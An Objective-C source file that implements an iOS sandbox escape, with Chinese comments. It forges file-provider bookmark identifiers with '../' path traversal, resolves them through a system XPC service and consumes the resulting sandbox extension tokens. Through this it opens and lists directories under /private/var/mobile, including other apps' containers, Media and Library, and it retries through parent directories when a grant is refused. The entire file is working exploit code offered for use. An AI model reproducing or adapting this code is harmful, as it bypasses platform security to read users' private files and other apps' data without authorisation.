#import "WQLHotdogToken.h"
#import <dispatch/dispatch.h>
#import "Hotd0gShim.h"
#import "WQLLog.h"
#import "WQLHotdogBplist.h"
#import "WQLHotdogCarrier.h"
#import "WQLHotdogXPC.h"
#import <dlfcn.h>
#import <errno.h>
#import <dirent.h>
#import <string.h>
#import <sys/stat.h>

typedef int64_t (*wqhd_consume_t)(const char *);
typedef int     (*wqhd_release_t)(int64_t);

static wqhd_consume_t gConsume = NULL;
static wqhd_release_t gRelease = NULL;

/// shim 拿到的 scope 由 shim 内部长期持有（不释放），这里只给调用方一个伪 handle
static const int64_t kWQHDShimHandle = 1000000;

static void wqt_release_handle(int64_t h)
{
    if (h > 0 && h != kWQHDShimHandle && gRelease) gRelease(h);
}

static NSString *const kContainersRoot = @"/private/var/mobile/Containers";
static NSString *const kMediaRoot      = @"/private/var/mobile/Media";
static NSString *const kLibraryRoot    = @"/private/var/mobile/Library";
static NSString *const kMobileRoot     = @"/private/var/mobile";
static NSString *const kPhotosProvider = @"com.apple.mobileslideshow.PhotosFileProvider";
static NSString *const kLocalProvider  = @"com.apple.FileProvider.LocalStorage";
static const uint32_t  kKeyFileProviderID = 0x2070;

static NSString *gLastDetail = @"未探测";
static NSMutableDictionary<NSString *, NSNumber *> *gFailed = nil;
static NSMutableSet<NSString *> *gShimOK = nil;
static NSRecursiveLock *gLock = nil;

static const NSTimeInterval kFailureRetry = 6.0;

static NSRecursiveLock *wqt_lock(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gLock = [NSRecursiveLock new];
        gFailed = [NSMutableDictionary new];
        gShimOK = [NSMutableSet new];
    });
    return gLock;
}

static BOOL wqt_load_symbols(void)
{
    static dispatch_once_t once;
    static BOOL ok = NO;
    dispatch_once(&once, ^{
        void *h = dlopen("/usr/lib/libsandbox.dylib", RTLD_LAZY) ?: dlopen(NULL, RTLD_LAZY);
        if (h) {
            gConsume = (wqhd_consume_t)dlsym(h, "sandbox_extension_consume");
            gRelease = (wqhd_release_t)dlsym(h, "sandbox_extension_release");
        }
        ok = (gConsume && gRelease);
    });
    return ok;
}

static NSString *wqt_canon(NSString *path)
{
    NSString *p = (path ?: @"").stringByStandardizingPath;
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    return p;
}

static BOOL wqt_under(NSString *path, NSString *root)
{
    return [path isEqualToString:root] || [path hasPrefix:[root stringByAppendingString:@"/"]];
}

/// Photos 原语的 item：从它自己的树 4 层 ../ 翻出去
static NSString *wqt_photos_item(NSString *c)
{
    if ([c isEqualToString:kMobileRoot]) return @"../../../../..";
    if ([c isEqualToString:kMediaRoot]) return @"../../../../../Media";
    if ([c hasPrefix:[kMediaRoot stringByAppendingString:@"/"]])
        return [@"../../../../../Media" stringByAppendingString:[c substringFromIndex:kMediaRoot.length]];
    if ([c isEqualToString:kLibraryRoot]) return @"../../../../../Library";
    if ([c hasPrefix:[kLibraryRoot stringByAppendingString:@"/"]])
        return [@"../../../../../Library" stringByAppendingString:[c substringFromIndex:kLibraryRoot.length]];
    if ([c isEqualToString:kContainersRoot]) return @"../../../..";
    if ([c hasPrefix:[kContainersRoot stringByAppendingString:@"/"]])
        return [@"../../../../" stringByAppendingString:[c substringFromIndex:kContainersRoot.length + 1]];
    return nil;
}

static BOOL wqt_openable(NSString *path)
{
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
    if (fd >= 0) { close(fd); return YES; }
    return errno != EPERM;
}

static int64_t wqt_consume(NSData *scope)
{
    if (!scope.length || !gConsume) return WQLHDStatusNoToken;
    return gConsume(scope.bytes);
}

static BOOL wqt_recently_failed(NSString *path)
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    NSNumber *t = gFailed[path];
    BOOL bad = (t && CFAbsoluteTimeGetCurrent() - t.doubleValue < kFailureRetry);
    [l unlock];
    return bad;
}

static void wqt_note_failure(NSString *path)
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    gFailed[path] = @(CFAbsoluteTimeGetCurrent());
    [l unlock];
}

static void wqt_set_detail(NSString *detail)
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    gLastDetail = detail ?: @"";
    [l unlock];
}

/// 用伪造的 fp 标识签一次
static int64_t wqt_forge(NSString *provider, NSString *item, NSData *carrier, NSString *blob)
{
    if (!carrier.length || !blob.length) return WQLHDStatusNoToken;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, @"", item];
    NSData *forged = [WQLHotdogBplist bookmark:carrier settingKey:kKeyFileProviderID toASCII:fpid];
    if (!forged.length) return WQLHDStatusNoToken;

    NSData *scope = nil;
    NSString *resolved = nil;
    NSString *err = nil;
    if (![WQLHotdogXPC resolveBookmark:forged path:&resolved scope:&scope timeout:3.0 error:&err]) {
        return WQLHDStatusNoToken;
    }
    int64_t h = wqt_consume(scope);
    if (h <= 0) return WQLHDStatusNoToken;
    return h;
}

static unsigned long long wqt_inode_for(NSString *path, int depth);

static int64_t wqt_token_for(NSString *path, int depth);

static unsigned long long wqt_inode_for(NSString *path, int depth)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0 && st.st_ino) return st.st_ino;
    if (depth <= 0) return 0;

    // lstat 被拒：向上一级，授权父目录后 readdir 找 d_ino（最多 3 层，父目录可 stat 故不会递归）
    NSString *parent = path.stringByDeletingLastPathComponent;
    if (!parent.length || [parent isEqualToString:path]) return 0;
    int64_t ph = wqt_token_for(parent, depth - 1);
    if (ph <= 0) return 0;
    DIR *d = opendir(parent.fileSystemRepresentation);
    if (!d) { wqt_release_handle(ph); return 0; }
    unsigned long long ino = 0;
    const char *want = path.lastPathComponent.fileSystemRepresentation;
    struct dirent *e = NULL;
    while ((e = readdir(d))) {
        if (want && strcmp(e->d_name, want) == 0) { ino = e->d_ino; break; }
    }
    closedir(d);
    wqt_release_handle(ph);
    return ino;
}

static int64_t wqt_try_photos(NSString *c, NSData *carrier, NSString *blob)
{
    NSString *item = wqt_photos_item(c);
    if (!item.length) return WQLHDStatusUnsupported;
    int64_t h = wqt_forge(kPhotosProvider, item, carrier, blob);
    if (h > 0 && !wqt_openable(c)) { wqt_release_handle(h); return WQLHDStatusNoOpen; }
    return h;
}

static int64_t wqt_try_fid(NSString *c, NSData *carrier, NSString *blob, int depth)
{
    unsigned long long ino = wqt_inode_for(c, depth);
    if (!ino) return WQLHDStatusNoInode;
    NSString *item = [NSString stringWithFormat:@"fid=%llu", ino];
    int64_t h = wqt_forge(kLocalProvider, item, carrier, blob);
    if (h > 0 && !wqt_openable(c)) { wqt_release_handle(h); return WQLHDStatusNoOpen; }
    return h;
}

static int64_t wqt_try_plain(NSString *c)
{
    NSURL *u = [NSURL fileURLWithPath:c];
    NSData *bm = [u bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:NULL];
    if (!bm.length) return WQLHDStatusNoToken;
    NSData *scope = nil;
    NSString *p = nil;
    NSString *err = nil;
    if (![WQLHotdogXPC resolveBookmark:bm path:&p scope:&scope timeout:8.0 error:&err]) return WQLHDStatusNoToken;
    int64_t h = wqt_consume(scope);
    if (h <= 0) return WQLHDStatusNoToken;
    if (!wqt_openable(c)) { wqt_release_handle(h); return WQLHDStatusNoOpen; }
    return h;
}

static BOOL wqt_shim_signed(NSString *c)
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    BOOL ok = [gShimOK containsObject:c];
    [l unlock];
    return ok;
}

static void wqt_shim_mark(NSString *c)
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    [gShimOK addObject:c];
    [l unlock];
}

/// shim（hotd0g 官方 Photos 原语）：Media / Containers 的任意路径都能直接签，
/// 与相册走的是同一条路。scope 由 shim 内部持有，所以只返回伪 handle。
static BOOL wqt_shim_grant(NSString *c)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        hd_set_logger(^(NSString *line) { WQLLogLine(@"[hotd0g] %@", line); });
    });

    if (wqt_shim_signed(c) && wqt_openable(c)) return YES;   // 本次进程已签过

    NSDictionary *r = hd_photos_grant(c);
    if (![r[@"ok"] boolValue]) {
        WQLLogLine(@"[hotd0g] shim %@ 失败（%@）", c.lastPathComponent ?: c,
                   r[@"stage"] ?: r[@"error"] ?: @"?");
        return NO;
    }
    if (!wqt_openable(c)) {
        WQLLogLine(@"[hotd0g] shim %@ 签成功但路径仍打不开", c.lastPathComponent ?: c);
        return NO;
    }
    wqt_shim_mark(c);
    return YES;
}

/// 自身签不到时，逐级向上给父目录补签（最多 2 层）：
/// InternalDaemon / PluginKitPlugin 这类根，整目录签会被拒，但父级 Containers/Data 常常能签下来
static BOOL wqt_shim_grant_with_parents(NSString *c)
{
    if (wqt_shim_grant(c)) return YES;

    NSString *p = c.stringByDeletingLastPathComponent;
    for (int i = 0; i < 2 && p.length > 1; i++) {
        if (wqt_shim_grant(p) && wqt_openable(c)) {
            WQLLogLine(@"[hotd0g] 父目录补签生效：%@（根 %@）", c.lastPathComponent ?: c, p);
            return YES;
        }
        p = p.stringByDeletingLastPathComponent;
    }
    return NO;
}

static int64_t wqt_token_for(NSString *path, int depth)
{
    NSString *c = wqt_canon(path);
    if (!wqt_load_symbols()) return WQLHDStatusNoToken;
    if (![WQLHotdogToken supportsPath:c]) return WQLHDStatusUnsupported;
    if (wqt_recently_failed(c)) return WQLHDStatusNoToken;

    // 第一优先：shim（与相册同一条 Photos 原语，实测可用），不依赖自研 carrier
    if (wqt_shim_grant_with_parents(c)) {
        wqt_set_detail([NSString stringWithFormat:@"shim（%@）", c.lastPathComponent ?: c]);
        return kWQHDShimHandle;
    }

    NSString *err = nil;
    if (![WQLHotdogXPC connectWithError:&err]) {
        wqt_set_detail(err ?: @"siriactionsd 不可达");
        wqt_note_failure(c);
        return WQLHDStatusNoService;
    }

    NSData *carrier = nil;
    NSString *blob = nil;
    BOOL hasCarrier = [WQLHotdogCarrier ensureWithBM:&carrier blob:&blob];
    int64_t h = WQLHDStatusNoToken;
    int64_t photosCode = 0, fidCode = 0, plainCode = 0;

    if (hasCarrier) {
        photosCode = h = wqt_try_photos(c, carrier, blob);
        if (h <= 0) fidCode = h = wqt_try_fid(c, carrier, blob, depth);
        // Library 子路径被拒时，用 Library 根的授权代开
        if (h <= 0 && wqt_under(c, kLibraryRoot) && ![c isEqualToString:kLibraryRoot]) {
            int64_t lh = wqt_try_photos(kLibraryRoot, carrier, blob);
            if (lh <= 0) lh = wqt_try_fid(kLibraryRoot, carrier, blob, depth);
            if (lh > 0 && wqt_openable(c)) h = lh;
            else if (lh > 0) wqt_release_handle(lh);
        }
    }
    // 无 carrier 或伪造全败：plain bookmark（iOS 15–17 有效；18+ 容器路径会被拒）
    if (h <= 0) plainCode = h = wqt_try_plain(c);

    if (h > 0) {
        wqt_set_detail([NSString stringWithFormat:@"active（%@）", c.lastPathComponent ?: c]);
        return h;
    }

    wqt_set_detail([NSString stringWithFormat:
                    @"%@：%@（photos=%lld fid=%lld plain=%lld）",
                    hasCarrier ? @"伪造路线被拒" : @"no carrier",
                    c.lastPathComponent ?: c,
                    (long long)photosCode, (long long)fidCode, (long long)plainCode]);
    wqt_note_failure(c);
    return (h < 0 && h >= -105) ? h : WQLHDStatusNoToken;
}

@implementation WQLHotdogToken

+ (BOOL)supportsPath:(NSString *)path
{
    NSString *c = wqt_canon(path);
    if (!c.length) return NO;
    return [c isEqualToString:kMobileRoot] ||
           wqt_under(c, kContainersRoot) ||
           wqt_under(c, kMediaRoot) ||
           wqt_under(c, kLibraryRoot);
}

+ (int64_t)tokenForPath:(NSString *)path detail:(NSString **)detail
{
    int64_t h = wqt_token_for(path, 3);
    if (detail) *detail = gLastDetail;
    return h;
}

+ (NSArray<NSString *> *)listDirectory:(NSString *)path
{
    NSString *c = wqt_canon(path);
    if (![self supportsPath:c]) return nil;

    int64_t h = -1;
    DIR *d = opendir(c.fileSystemRepresentation);
    if (!d) {
        h = [self tokenForPath:c detail:NULL];
        if (h <= 0) return nil;
        d = opendir(c.fileSystemRepresentation);
        if (!d) {
            int e = errno;
            wqt_set_detail([NSString stringWithFormat:@"已签但 opendir 失败 errno=%d", e]);
            WQLLogLine(@"[hotd0g] listDirectory %@：签到了但 opendir 失败 errno=%d",
                       c.lastPathComponent ?: c, e);
            wqt_release_handle(h);
            return nil;
        }
    }

    NSMutableArray<NSString *> *names = [NSMutableArray array];
    struct dirent *e = NULL;
    int readErr = 0;
    // 关键：清掉第一次 opendir 失败残留的 errno（EPERM）。
    // readdir 到目录结尾不清 errno，残留的 EPERM 会把完整结果误判成"部分读取失败"。
    errno = 0;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *n = [NSString stringWithUTF8String:e->d_name];
        if (n.length) [names addObject:n];
    }
    if (errno) readErr = errno;
    closedir(d);
    if (h > 0) wqt_release_handle(h);
    if (readErr) return nil;               // 部分结果按失败处理

    NSMutableArray<NSString *> *out = [NSMutableArray arrayWithCapacity:names.count];
    for (NSString *n in names) [out addObject:[c stringByAppendingPathComponent:n]];
    return out;
}

+ (void)releaseHandle:(int64_t)handle
{
    wqt_release_handle(handle);      // shim 的伪 handle 在这里会被跳过
}

+ (BOOL)shimAvailable
{
    static BOOL cached = NO;
    static CFAbsoluteTime at = 0;
    static NSRecursiveLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSRecursiveLock new]; });

    [lock lock];
    if (at > 0 && CFAbsoluteTimeGetCurrent() - at < 60) {
        BOOL v = cached;
        [lock unlock];
        return v;
    }
    [lock unlock];

    // 用 Containers 下一个必然存在的目录实测（和相册同一条 shim 路）
    BOOL ok = wqt_shim_grant(@"/private/var/mobile/Containers/Data/Application");

    [lock lock];
    cached = ok;
    at = CFAbsoluteTimeGetCurrent();
    [lock unlock];
    return ok;
}

+ (NSString *)lastDetail { return gLastDetail ?: @""; }

+ (void)reset
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    [gFailed removeAllObjects];
    gLastDetail = @"已重置";
    [l unlock];
    [WQLHotdogXPC reset];
}

@end